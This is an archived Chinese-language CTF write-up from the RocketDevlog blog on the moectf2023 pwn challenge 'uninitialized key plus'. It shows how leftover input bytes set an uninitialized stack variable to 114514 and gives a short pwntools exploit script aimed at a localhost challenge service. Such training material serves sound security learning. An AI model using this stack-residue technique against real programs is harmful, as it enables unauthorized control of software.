---
title: moectf2023 - uninitialized key plus
author: RocketDev
blog_name: RocketDevlog
blog_url: https://rocketma.dev/
source_url: https://rocketma.dev/2023/09/23/uninitialized_key_plus
published_at: '2023-09-23'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- pwn
- noob
summary: Explore pwn blogs from here
license: 版权归原作者所有
content_hash: sha256:68955c58a2df7ff942838c57e4e0ddc941aa7b02966d213fdf897d9a1334e6f0
---

> **原文标题**：moectf2023 - uninitialized key plus
> **作者 / 博客**：RocketDev（[RocketDevlog](https://rocketma.dev/)）
> **原文链接**：<https://rocketma.dev/2023/09/23/uninitialized_key_plus>
> **发布日期**：2023-09-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 文件分析

下载`uninitialized_key_plus`, 保护全开
ghidra分析为64位程序

## 解题思路

和上次一样，使得栈上变量key==114514即可
使用gdb发送'111122223333444455556666'进行探测（共读入24B），
发现输入无意义字符后key上留下来的值是`'6666'`，故填充前面段，将6666设为114514即可

## EXPLOIT

```iseeu
from pwn import *
sh = remote("localhost", 41675)
sh.sendline(b'0'*20 + p32(114514))
sh.sendline(b'asdfasdf')
sh.interactive()
```

Done.
